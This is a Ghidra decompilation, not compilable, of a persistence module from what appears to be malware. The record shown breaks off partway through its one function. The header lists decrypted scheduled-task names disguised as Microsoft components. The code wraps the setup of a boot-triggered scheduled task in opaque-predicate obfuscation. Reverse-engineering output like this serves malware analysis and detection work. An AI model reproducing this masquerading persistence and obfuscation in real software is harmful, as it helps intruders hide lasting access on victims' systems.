/*
 * agent/persistence.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 32   range: 0x14005f6f0 - 0x140077380
 *
 * decrypted strings in this module:
 *   0x14006ae70  "Updates compatibility database"
 *   0x14006afc0  "BootTrigger"
 *   0x140076f40  "Handles restoring settings from the cloud"
 *   0x140076f90  "TimeRepetition"
 *   0x140077150  "\Microsoft\Windows\SoftwareProtectionPlatform"
 *   0x1400771a0  "SvcRestartTaskWindowsLogins"
 *   0x1400771f0  "\Microsoft\Windows\RegisterDeviceAccountChange"
 *   0x140077240  "ProgramDataUpdate"
 *   0x140077290  "\Microsoft\Windows\EDP"
 *   0x1400772e0  "ScheduledDef"
 *   0x140077330  "\Microsoft\Location"
 *   0x140077380  "MicrosoftUpdaterMachineCore"
 */

/* ---- persistence_task_boottrigger @ 0x14005f6f0 ---- */
int persistence_task_boottrigger(LPCWSTR param_1,LPCWSTR param_2,LPCWSTR param_3,uint param_4)

{
  ushort uVar1;
  ushort uVar2;
  ushort uVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  short sVar7;
  uint uVar8;
  uint uVar9;
  int iVar10;
  LPCWSTR pWVar11;
  uint uVar12;
  undefined1 local_759;
  undefined4 local_758;
  int local_754;
  undefined4 local_750;
  int local_74c;
  int local_748;
  undefined1 local_744;
  undefined1 local_740;
  undefined1 local_73c;
  undefined1 local_738;
  undefined1 local_734;
  undefined1 local_730;
  undefined1 local_72c;
  undefined1 local_728;
  undefined1 local_724;
  undefined1 local_720;
  undefined1 local_71c;
  undefined1 local_718;
  undefined1 local_714;
  undefined1 local_710;
  undefined1 local_70c;
  undefined1 local_708;
  undefined1 local_704;
  undefined1 local_700;
  undefined1 local_6fc;
  undefined1 local_6f8;
  undefined1 local_6f4;
  undefined1 local_6f0;
  undefined1 local_6ec;
  undefined1 local_6e8;
  undefined1 local_6e4;
  undefined1 local_6e0;
  undefined1 local_6dc;
  undefined1 local_6d8;
  undefined1 local_6d4;
  undefined1 local_6d0;
  undefined1 local_6cc;
  undefined1 local_6c8;
  undefined1 local_6c4;
  undefined1 local_6c0;
  undefined1 local_6bc;
  undefined1 local_6b8;
  undefined1 local_6b4;
  undefined1 local_6b0;
  undefined1 local_6ac;
  undefined1 local_6a8;
  undefined1 local_6a4;
  undefined1 local_6a0;
  undefined1 local_69c;
  undefined1 local_698;
  undefined1 local_694;
  undefined1 local_690;
  undefined1 local_68c;
  undefined1 local_688;
  undefined1 local_684;
  undefined1 local_680;
  undefined1 local_67c;
  undefined1 local_678;
  undefined1 local_674;
  undefined1 local_670;
  undefined1 local_66c;
  undefined1 local_668;
  undefined1 local_664;
  undefined1 local_660;
  undefined1 local_65c;
  undefined1 local_658;
  undefined1 local_654;
  undefined1 local_650;
  undefined1 local_64c;
  undefined1 local_648;
  undefined1 local_644;
  undefined1 local_640;
  undefined1 local_63c;
  undefined1 local_638;
  undefined1 local_634;
  undefined1 local_630;
  undefined1 local_62c;
  undefined1 local_628;
  undefined1 local_624;
  undefined1 local_620;
  undefined1 local_61c;
  undefined1 local_618;
  undefined1 local_614;
  undefined1 local_610;
  undefined1 local_60c;
  undefined1 local_608;
  undefined1 local_604;
  undefined1 local_600;
  undefined1 local_5fc;
  undefined1 local_5f8;
  undefined1 local_5f4;
  undefined1 local_5f0;
  undefined1 local_5ec;
  undefined1 local_5e8;
  undefined1 local_5e4;
  undefined1 local_5e0;
  undefined1 local_5dc;
  undefined1 local_5d8;
  undefined1 local_5d4;
  undefined1 local_5d0;
  undefined1 local_5cc;
  undefined1 local_5c8;
  undefined1 local_5c4;
  undefined1 local_5c0;
  undefined1 local_5bc;
  undefined1 local_5b8;
  undefined1 local_5b4;
  undefined1 local_5b0;
  undefined1 local_5ac;
  undefined1 local_5a8;
  undefined1 local_5a4;
  undefined1 local_5a0;
  undefined1 local_59c;
  undefined1 local_598;
  undefined1 local_594;
  undefined1 local_590;
  undefined1 local_58c;
  undefined1 local_588;
  undefined1 local_584;
  undefined1 local_580;
  undefined1 local_57c;
  undefined1 local_578;
  undefined1 local_574;
  undefined1 local_570;
  undefined1 local_56c;
  undefined1 local_568;
  undefined1 local_564;
  undefined1 local_560;
  undefined1 local_55c;
  undefined1 local_558;
  undefined1 local_554;
  undefined1 local_550;
  undefined1 local_54c;
  undefined1 local_548;
  undefined1 local_544;
  undefined1 local_540;
  undefined1 local_53c;
  undefined1 local_538;
  undefined1 local_534;
  undefined1 local_530;
  undefined1 local_52c;
  undefined1 local_528;
  undefined1 local_524;
  undefined1 local_520;
  undefined1 local_51c;
  undefined1 local_518;
  undefined1 local_514;
  undefined1 local_510;
  undefined1 local_50c;
  undefined1 local_508;
  undefined1 local_504;
  undefined1 local_500;
  undefined1 local_4fc;
  undefined1 local_4f8;
  undefined1 local_4f4;
  undefined1 local_4f0;
  undefined1 local_4ec;
  undefined1 local_4e8;
  undefined1 local_4e4;
  undefined1 local_4e0;
  undefined1 local_4dc;
  undefined1 local_4d8;
  undefined1 local_4d4;
  undefined1 local_4d0;
  undefined1 local_4cc;
  undefined1 local_4c8;
  undefined1 local_4c4;
  undefined1 local_4c0;
  undefined1 local_4bc;
  undefined1 local_4b8;
  undefined1 local_4b4;
  undefined1 local_4b0;
  undefined1 local_4ac;
  undefined1 local_4a8;
  undefined1 local_4a4;
  undefined1 local_4a0;
  undefined1 local_49c;
  undefined1 local_498;
  undefined1 local_494;
  undefined1 local_490;
  undefined1 local_48c;
  undefined1 local_488;
  undefined1 local_484;
  undefined1 local_480;
  undefined1 local_47c;
  undefined1 local_478;
  undefined1 local_474;
  undefined1 local_470;
  undefined1 local_46c;
  undefined1 local_468;
  undefined1 local_464;
  undefined1 local_460;
  undefined1 local_45c;
  undefined1 local_458;
  undefined1 local_454;
  undefined1 local_450;
  undefined1 local_44c;
  undefined1 local_448;
  undefined1 local_444;
  undefined1 local_440;
  undefined1 local_43c;
  undefined1 local_438;
  undefined1 local_434;
  undefined1 local_430;
  undefined1 local_42c;
  undefined1 local_428;
  undefined1 local_424;
  undefined1 local_420;
  undefined1 local_41c;
  undefined1 local_418;
  undefined1 local_414;
  undefined1 local_410;
  undefined1 local_40c;
  undefined1 local_408;
  undefined1 local_404;
  undefined1 local_400;
  undefined1 local_3fc;
  undefined1 local_3f8;
  undefined1 local_3f4;
  undefined1 local_3f0;
  undefined1 local_3ec;
  undefined1 local_3e8;
  undefined1 local_3e4;
  undefined1 local_3e0;
  undefined1 local_3dc;
  undefined1 local_3d8;
  undefined1 local_3d4;
  undefined1 local_3d0;
  undefined1 local_3cc;
  undefined1 local_3c8;
  undefined1 local_3c4;
  undefined1 local_3c0;
  undefined1 local_3bc;
  undefined1 local_3b8;
  undefined1 local_3b4;
  undefined1 local_3b0;
  undefined1 local_3ac;
  undefined1 local_3a8;
  undefined1 local_3a4;
  undefined1 local_3a0;
  undefined1 local_39c;
  undefined1 local_398;
  undefined1 local_394;
  undefined1 local_390;
  undefined1 local_38c;
  undefined1 local_388;
  undefined1 local_384;
  undefined1 local_380;
  undefined1 local_37c;
  undefined1 local_378;
  undefined1 local_374;
  undefined1 local_370;
  undefined1 local_36c;
  undefined1 local_368;
  undefined1 local_364;
  undefined1 local_360;
  undefined1 local_35c;
  undefined1 local_358;
  undefined1 local_354;
  undefined1 local_350;
  undefined1 local_34c;
  undefined1 local_348;
  undefined1 local_344;
  undefined1 local_340;
  undefined1 local_33c;
  undefined1 local_338;
  undefined1 local_334;
  undefined1 local_330;
  undefined1 local_32c;
  undefined1 local_328;
  undefined1 local_324;
  undefined1 local_320;
  undefined1 local_31c;
  undefined1 local_318;
  undefined1 local_314;
  undefined1 local_310;
  undefined1 local_30c;
  undefined1 local_308;
  undefined1 local_304;
  undefined1 local_300;
  undefined1 local_2fc;
  undefined1 local_2f8;
  undefined1 local_2f4;
  undefined1 local_2f0;
  undefined1 local_2ec;
  undefined1 local_2e8;
  undefined1 local_2e4;
  undefined1 local_2e0;
  undefined1 local_2dc;
  undefined1 local_2d8;
  undefined1 local_2d4;
  undefined1 local_2d0;
  undefined1 local_2cc;
  undefined1 local_2c8;
  undefined1 local_2c4;
  undefined1 local_2c0;
  undefined1 local_2bc;
  undefined1 local_2b8;
  undefined1 local_2b4;
  undefined1 local_2b0;
  undefined1 local_2ac;
  undefined1 local_2a8;
  undefined1 local_2a4;
  undefined1 local_2a0;
  undefined1 local_29c;
  undefined1 local_298;
  undefined1 local_294;
  undefined1 local_290;
  undefined1 local_28c;
  undefined1 local_288;
  undefined1 local_284;
  undefined1 local_280;
  undefined1 local_27c;
  undefined1 local_278;
  undefined1 local_274;
  undefined1 local_270;
  undefined1 local_26c;
  undefined1 local_268;
  undefined1 local_264;
  undefined1 local_260;
  undefined1 local_25c;
  undefined1 local_258;
  undefined1 local_254;
  undefined1 local_250;
  undefined1 local_24c;
  longlong *local_248;
  longlong *local_240;
  uint local_234;
  longlong *local_230;
  undefined8 local_228;
  undefined8 local_220;
  undefined8 local_218;
  longlong *local_210;
  short local_204;
  longlong *local_200;
  longlong local_1f8;
  longlong *local_1f0;
  undefined8 *local_1e8;
  longlong *local_1e0;
  undefined8 *local_1d8;
  longlong *local_1d0;
  longlong *local_1c8;
  longlong *local_1c0;
  uint local_1b4;
  int local_1b0;
  uint local_1ac;
  longlong local_1a8;
  longlong *local_1a0;
  longlong local_198;
  longlong local_190;
  longlong local_188;
  longlong local_180;
  longlong local_178;
  longlong local_170;
  longlong local_168;
  LPCWSTR local_160;
  LPCWSTR local_158;
  LPCWSTR local_150;
  int local_144;
  longlong local_140;
  short local_138 [16];
  undefined8 local_118;
  undefined8 local_110;
  undefined8 local_108;
  undefined8 local_100;
  undefined8 local_f8;
  undefined8 local_f0;
  undefined8 local_e8;
  undefined8 local_e0;
  undefined8 local_d8;
  undefined8 local_d0;
  undefined8 local_c8;
  undefined8 local_c0;
  undefined8 local_b8;
  undefined8 local_b0;
  undefined8 local_a8;
  undefined8 local_a0;
  undefined8 local_98;
  undefined8 local_90;
  undefined8 local_88;
  undefined8 local_80;
  undefined8 local_78;
  undefined8 local_70;
  undefined8 local_68;
  undefined8 local_60;
  WCHAR local_58 [36];
  
  local_1ac = (uint)&local_759 ^ 0xdf94c7af;
  uVar8 = (uint)&local_759 ^ 0x909d843;
  local_758 = 0xafea7a37;
  local_750 = 0x2edc223f;
  if (param_1 != (LPCWSTR)0x0) {
    uVar9 = uVar8 ^ (uint)&local_759 ^ 0xd358859c;
    uVar12 = uVar9 + 0x65d5b48;
    local_744 = (uVar12 + (uVar9 ^ uVar12) * 0x65d5b49 >> 0x12 & 1) == 0;
    if (!(bool)local_744) {
      uVar9 = 0;
      do {
        uVar9 = uVar9 + 1;
      } while (uVar9 < ((uint)&local_759 & 3) + 1);
      local_740 = 0;
    }
    uVar9 = uVar8 ^ (uint)&local_759 ^ 0xaa40d671;
    uVar12 = uVar9 + 0xda08aa4f;
    local_73c = (uVar12 + (uVar9 ^ uVar12) * -0x25f755b1 >> 0x15 & 1) == 0;
    if (!(bool)local_73c) {
      uVar9 = 0;
      do {
        uVar9 = uVar9 + 1;
      } while (uVar9 < ((uint)&local_759 & 3) + 1);
      local_738 = 0;
    }
    local_734 = (((uVar8 ^ (uint)&local_759) + 0xd945fb5 ^ 0x3a5eeb9c) * 0x55a14800 >> 0x18 & 1) ==
                0;
    if (!(bool)local_734) {
      uVar9 = 0;
      do {
        uVar9 = uVar9 + 1;
      } while (uVar9 < ((uint)&local_759 & 3) + 1);
      local_730 = 0;
    }
    if (*param_1 != L'\0') {
      uVar9 = uVar8 ^ (uint)&local_759 ^ 0x1beb88ca;
      uVar12 = uVar9 + 0x9b128d1e;
      local_72c = (uVar12 + (uVar9 ^ uVar12) * -0x64ed72e1 >> 0x1d & 1) == 0;
      if (!(bool)local_72c) {
        uVar9 = 0;
        do {
          uVar9 = uVar9 + 1;
        } while (uVar9 < ((uint)&local_759 & 3) + 1);
        local_728 = 0;
      }
      local_724 = ((uVar8 ^ (uint)&local_759 ^ 0xebf6d54e) * 0x8d7e580 >> 0x1a & 1) == 0;
      if (!(bool)local_724) {
        uVar9 = 0;
        do {
          uVar9 = uVar9 + 1;
        } while (uVar9 < ((uint)&local_759 & 3) + 1);
        local_720 = 0;
      }
      if (param_2 != (LPCWSTR)0x0) {
        uVar9 = uVar8 ^ (uint)&local_759 ^ 0xf6ab73b2;
        local_71c = ((uVar9 * -0x73ddac80 ^ uVar9 * 0x1b1844a7 >> 0xd) >> 7 & 1) == 0;
        if (!(bool)local_71c) {
          uVar9 = 0;
          do {
            uVar9 = uVar9 + 1;
          } while (uVar9 < ((uint)&local_759 & 3) + 1);
          local_718 = 0;
        }
        uVar9 = uVar8 ^ (uint)&local_759 ^ 0xffcf3fa9;
        uVar12 = uVar9 + 0x3f8e19b9;
        local_714 = (uVar12 + (uVar9 ^ uVar12) * 0x3f8e19b9 >> 8 & 1) == 0;
        if (!(bool)local_714) {
          uVar9 = 0;
          do {
            uVar9 = uVar9 + 1;
          } while (uVar9 < ((uint)&local_759 & 3) + 1);
          local_710 = 0;
        }
        uVar9 = uVar8 ^ (uint)&local_759 ^ 0x1ec96e3f;
        uVar12 = uVar9 + 0xb7dc2886;
        local_70c = (uVar12 + (uVar9 ^ uVar12) * -0x4823d779 >> 0x12 & 1) == 0;
        if (!(bool)local_70c) {
          uVar9 = 0;
          do {
            uVar9 = uVar9 + 1;
          } while (uVar9 < ((uint)&local_759 & 3) + 1);
          local_708 = 0;
        }
        if (*param_2 != L'\0') {
          local_754 = 0x80004005;
          local_1b4 = param_4;
          local_160 = param_1;
          local_158 = param_2;
          local_150 = param_3;
          FUN_1400a4370((undefined2 *)&local_228);
          local_704 = ((uVar8 ^ (uint)&local_759 ^ 0x5f7d9b83) * 0x7941ba80 >> 0x1d & 1) == 0;
          if (!(bool)local_704) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
            local_700 = 0;
          }
          local_6fc = (((uVar8 ^ (uint)&local_759) + 0xd38eae4e ^ 0xc2bec61b) * 0x11306855 >> 0x19 &
                      1) == 0;
          if (!(bool)local_6fc) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
            local_6f8 = 0;
          }
          local_230 = (longlong *)0x0;
          local_210 = (longlong *)0x0;
          local_240 = (longlong *)0x0;
          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x9ab8f5f6;
          local_6f4 = ((uVar9 * 0x3f455380 ^ uVar9 * -0x51817559 >> 0xd) >> 0xe & 1) == 0;
          if (!(bool)local_6f4) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
            local_6f0 = 0;
          }
          local_1c0 = (longlong *)0x0;
          local_1c8 = (longlong *)0x0;
          local_248 = (longlong *)0x0;
          local_6ec = (((uVar8 ^ (uint)&local_759) + 0xac4fe146 ^ 0xca1a0065) * -0x50f6e800 >> 0x1a
                      & 1) == 0;
          if (!(bool)local_6ec) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
            local_6e8 = 0;
          }
          local_1d0 = (longlong *)0x0;
          local_1d8 = (undefined8 *)0x0;
          local_200 = (longlong *)0x0;
          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x63fc1153;
          uVar12 = uVar9 + 0x913d925e;
          local_6e4 = (uVar12 + (uVar9 ^ uVar12) * -0x6ec26da1 >> 0xf & 1) == 0;
          if (!(bool)local_6e4) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
            local_6e0 = 0;
          }
          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x5e925cbd;
          uVar12 = uVar9 + 0x56002d21;
          local_6dc = (uVar12 + (uVar9 ^ uVar12) * 0x56002d21 >> 0xe & 1) == 0;
          if (!(bool)local_6dc) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
            local_6d8 = 0;
          }
          local_1e0 = (longlong *)0x0;
          local_1e8 = (undefined8 *)0x0;
          local_1f0 = (longlong *)0x0;
          local_198 = 0;
          local_6d4 = (((uVar8 ^ (uint)&local_759) + 0x80190e0d ^ 0x25495c84) * -0x7d6bb800 >> 0x18
                      & 1) == 0;
          if (!(bool)local_6d4) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
            local_6d0 = 0;
          }
          local_144 = FUN_14006acf0();
          local_6cc = ((uVar8 ^ (uint)&local_759 ^ 0xe5ae0609) * 0x782fc617 >> 0x11 & 1) == 0;
          if (!(bool)local_6cc) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
            local_6c8 = 0;
          }
          local_6c4 = (((uVar8 ^ (uint)&local_759) + 0x9464bfdd ^ 0xfb146947) * 0x6f70d69b >> 0x1e &
                      1) == 0;
          if (!(bool)local_6c4) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
            local_6c0 = 0;
          }
          uVar9 = uVar8 ^ (uint)&local_759 ^ 0xd765ffa3;
          uVar12 = uVar9 + 0xbab93979;
          local_6bc = (uVar12 + (uVar9 ^ uVar12) * -0x4546c687 >> 2 & 1) == 0;
          if (!(bool)local_6bc) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
            local_6b8 = 0;
          }
          local_754 = (*DAT_1400c3830)(0,0);
          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x735cdf2c;
          local_6b4 = ((uVar9 * -0xd470880 ^ uVar9 * -0x761a8e11 >> 0xd) >> 0xd & 1) == 0;
          if (!(bool)local_6b4) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
            local_6b0 = 0;
          }
          local_6ac = ((uVar8 ^ (uint)&local_759 ^ 0x57df6fce) * 0x78f2d1d1 >> 0xd & 1) == 0;
          if (!(bool)local_6ac) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
            local_6a8 = 0;
          }
          uVar9 = uVar8 ^ (uint)&local_759 ^ 0xfea57cf1;
          uVar12 = uVar9 + 0x88924405;
          local_6a4 = (uVar12 + (uVar9 ^ uVar12) * -0x776dbbfb >> 0xb & 1) == 0;
          if (!(bool)local_6a4) {
            uVar9 = 0;
            do {
              uVar9 = uVar9 + 1;
            } while (uVar9 < ((uint)&local_759 & 3) + 1);
            local_6a0 = 0;
          }
          if (-1 < local_754) {
            local_69c = (((uVar8 ^ (uint)&local_759) + 0x79a1b642 ^ 0x1db3c7e2) * 0x641271a1 >> 0x1a
                        & 1) == 0;
            if (!(bool)local_69c) {
              uVar9 = 0;
              do {
                uVar9 = uVar9 + 1;
              } while (uVar9 < ((uint)&local_759 & 3) + 1);
              local_698 = 0;
            }
            local_694 = (((uVar8 ^ (uint)&local_759) + 0x22972613 ^ 0x410eab93) * -0x3393f800 >>
                         0x16 & 1) == 0;
            if (!(bool)local_694) {
              uVar9 = 0;
              do {
                uVar9 = uVar9 + 1;
              } while (uVar9 < ((uint)&local_759 & 3) + 1);
              local_690 = 0;
            }
            local_754 = (*DAT_1400c3838)(&DAT_1400a7014,0,1,&DAT_1400a7024,&local_230);
            local_68c = ((uVar8 ^ (uint)&local_759 ^ 0x1449d10c) * 0x3d49e380 >> 0x17 & 1) == 0;
            if (!(bool)local_68c) {
              uVar9 = 0;
              do {
                uVar9 = uVar9 + 1;
              } while (uVar9 < ((uint)&local_759 & 3) + 1);
              local_688 = 0;
            }
            local_684 = (((uVar8 ^ (uint)&local_759) + 0x5df583f6 ^ 0x485e5f3e) * 0x15abdcc9 >> 0x19
                        & 1) == 0;
            if (!(bool)local_684) {
              uVar9 = 0;
              do {
                uVar9 = uVar9 + 1;
              } while (uVar9 < ((uint)&local_759 & 3) + 1);
              local_680 = 0;
            }
            local_67c = (((uVar8 ^ (uint)&local_759) + 0x69e7801e ^ 0x3a25e031) * 0x13017800 >> 0xd
                        & 1) == 0;
            if (!(bool)local_67c) {
              uVar9 = 0;
              do {
                uVar9 = uVar9 + 1;
              } while (uVar9 < ((uint)&local_759 & 3) + 1);
              local_678 = 0;
            }
            if (-1 < local_754) {
              local_674 = ((uVar8 ^ (uint)&local_759 ^ 0x85b7e850) * -0x1f2e5e80 >> 0x1a & 1) == 0;
              if (!(bool)local_674) {
                uVar9 = 0;
                do {
                  uVar9 = uVar9 + 1;
                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                local_670 = 0;
              }
              if (local_230 != (longlong *)0x0) {
                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x8fcb4327;
                uVar12 = uVar9 + 0x9184b0b0;
                local_66c = (uVar12 + (uVar9 ^ uVar12) * -0x6e7b4f4f >> 0xd & 1) == 0;
                if (!(bool)local_66c) {
                  uVar9 = 0;
                  do {
                    uVar9 = uVar9 + 1;
                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                  local_668 = 0;
                }
                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x3c7838ea;
                uVar12 = uVar9 + 0xa722206a;
                local_664 = (uVar12 + (uVar9 ^ uVar12) * -0x58dddf95 >> 0x15 & 1) == 0;
                if (!(bool)local_664) {
                  uVar9 = 0;
                  do {
                    uVar9 = uVar9 + 1;
                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                  local_660 = 0;
                }
                local_70 = local_228;
                local_68 = local_220;
                local_60 = local_218;
                local_88 = local_228;
                local_80 = local_220;
                local_78 = local_218;
                local_a0 = local_228;
                local_98 = local_220;
                local_90 = local_218;
                local_65c = (((uVar8 ^ (uint)&local_759) + 0xe6a3d42f ^ 0xd16c12c3) * 0x37cfc6ed >>
                             0x18 & 1) == 0;
                if (!(bool)local_65c) {
                  uVar9 = 0;
                  do {
                    uVar9 = uVar9 + 1;
                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                  local_658 = 0;
                }
                local_b8 = local_228;
                local_b0 = local_220;
                local_a8 = local_218;
                uVar9 = uVar8 ^ (uint)&local_759 ^ 0xc1d2ca0e;
                uVar12 = uVar9 + 0xc3029261;
                local_654 = (uVar12 + (uVar9 ^ uVar12) * -0x3cfd6d9f >> 0xd & 1) == 0;
                if (!(bool)local_654) {
                  uVar9 = 0;
                  do {
                    uVar9 = uVar9 + 1;
                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                  local_650 = 0;
                }
                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x11235158;
                local_64c = ((uVar9 * -0x1c216580 ^ uVar9 * 0x37c7bd35 >> 0xd) >> 0xc & 1) == 0;
                if (!(bool)local_64c) {
                  uVar9 = 0;
                  do {
                    uVar9 = uVar9 + 1;
                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                  local_648 = 0;
                }
                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x4e3cdc84;
                local_644 = ((uVar9 * 0x7105e180 ^ uVar9 * -0x471df43d >> 0xd) >> 0x12 & 1) == 0;
                if (!(bool)local_644) {
                  uVar9 = 0;
                  do {
                    uVar9 = uVar9 + 1;
                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                  local_640 = 0;
                }
                local_754 = (**(code **)(*local_230 + 0x50))
                                      (local_230,&local_b8,&local_a0,&local_88,&local_70);
                local_63c = (((uVar8 ^ (uint)&local_759) + 0x3964234f ^ 0xa9663850) * 0x10d8f800 >>
                             0xc & 1) == 0;
                if (!(bool)local_63c) {
                  uVar9 = 0;
                  do {
                    uVar9 = uVar9 + 1;
                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                  local_638 = 0;
                }
                if (local_754 < 0) {
                  local_634 = ((uVar8 ^ (uint)&local_759 ^ 0xd638dd78) * 0x1f2bc8eb >> 0x12 & 1) ==
                              0;
                  if (!(bool)local_634) {
                    uVar9 = 0;
                    do {
                      uVar9 = uVar9 + 1;
                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                    local_630 = 0;
                  }
                }
                else {
                  if (local_150 == (LPCWSTR)0x0) {
LAB_140061167:
                    pWVar11 = L"\\";
                  }
                  else {
                    local_62c = -1 < (int)(((uVar8 ^ (uint)&local_759) + 0xbd2c1115 ^ 0x7bcc9ff1) *
                                          -0x391f711b);
                    if (!(bool)local_62c) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_628 = 0;
                    }
                    local_624 = (((uVar8 ^ (uint)&local_759) + 0x1ab53846 ^ 0xa14dc26e) *
                                 -0x382eb800 >> 0xb & 1) == 0;
                    if (!(bool)local_624) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_620 = 0;
                    }
                    if (*local_150 == L'\0') goto LAB_140061167;
                    local_61c = ((uVar8 ^ (uint)&local_759 ^ 0x79bdb2b2) * -0x10fa1973 >> 0x11 & 1)
                                == 0;
                    if (!(bool)local_61c) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_618 = 0;
                    }
                    pWVar11 = local_150;
                  }
                  local_1f8 = FUN_14006ade0(DAT_1400ab4f0,pWVar11);
                  local_754 = (**(code **)(*local_230 + 0x38))(local_230,local_1f8,&local_210);
                  if (local_754 < 0) {
LAB_1400612ec:
                    local_604 = (((uVar8 ^ (uint)&local_759) + 0x4093ffd1 ^ 0xd335baf4) *
                                 -0x6c59badb >> 0x1a & 1) == 0;
                    if (!(bool)local_604) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_600 = 0;
                    }
                    local_1a0 = (longlong *)0x0;
                    local_168 = FUN_14006ade0(DAT_1400ab4f0,L"\\");
                    uVar9 = uVar8 ^ (uint)&local_759 ^ 0x1fe84dd7;
                    uVar12 = uVar9 + 0xa5f198df;
                    local_5fc = (uVar12 + (uVar9 ^ uVar12) * -0x5a0e6721 >> 9 & 1) == 0;
                    if (!(bool)local_5fc) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_5f8 = 0;
                    }
                    uVar9 = uVar8 ^ (uint)&local_759 ^ 0x5606ee5f;
                    uVar12 = uVar9 + 0xfe05da04;
                    local_5f4 = (uVar12 + (uVar9 ^ uVar12) * -0x1fa25fb >> 0x16 & 1) == 0;
                    if (!(bool)local_5f4) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_5f0 = 0;
                    }
                    uVar9 = uVar8 ^ (uint)&local_759 ^ 0xdcc421b4;
                    uVar12 = uVar9 + 0x98bdf4cd;
                    local_5ec = (uVar12 + (uVar9 ^ uVar12) * -0x67420b33 >> 0x14 & 1) == 0;
                    if (!(bool)local_5ec) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_5e8 = 0;
                    }
                    iVar10 = (**(code **)(*local_230 + 0x38))(local_230,local_168,&local_1a0);
                    uVar9 = uVar8 ^ (uint)&local_759 ^ 0x8fcf2c61;
                    local_5e4 = ((uVar9 * 0x73e1ea80 ^ uVar9 * 0xae7c3d5 >> 0xd) >> 0xd & 1) == 0;
                    if (!(bool)local_5e4) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_5e0 = 0;
                    }
                    if ((-1 < iVar10) && (local_1a0 != (longlong *)0x0)) {
                      local_140 = 0;
                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0xf92f8f71;
                      uVar12 = uVar9 + 0x1231546;
                      local_5dc = (uVar12 + (uVar9 ^ uVar12) * 0x1231547 >> 0x19 & 1) == 0;
                      if (!(bool)local_5dc) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_5d8 = 0;
                      }
                      local_d0 = local_228;
                      local_c8 = local_220;
                      local_c0 = local_218;
                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0xb157e247;
                      local_5d4 = ((uVar9 * -0x1e551f80 ^ uVar9 * 0x75c355c1 >> 0xd) >> 0xd & 1) ==
                                  0;
                      if (!(bool)local_5d4) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_5d0 = 0;
                      }
                      (**(code **)(*local_1a0 + 0x58))(local_1a0,local_1f8,&local_d0,&local_140);
                      FUN_14006ae30(&local_140);
                      FUN_14006ae30((longlong *)&local_1a0);
                      local_754 = (**(code **)(*local_230 + 0x38))(local_230,local_1f8,&local_210);
                      uVar9 = uVar8 ^ (uint)&local_759;
                      uVar12 = uVar9 + 0x5f5f3aaf;
                      local_5cc = (uVar12 + (uVar9 ^ uVar12) * 0x5f5f3aaf & 1) == 0;
                      if (!(bool)local_5cc) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_5c8 = 0;
                      }
                    }
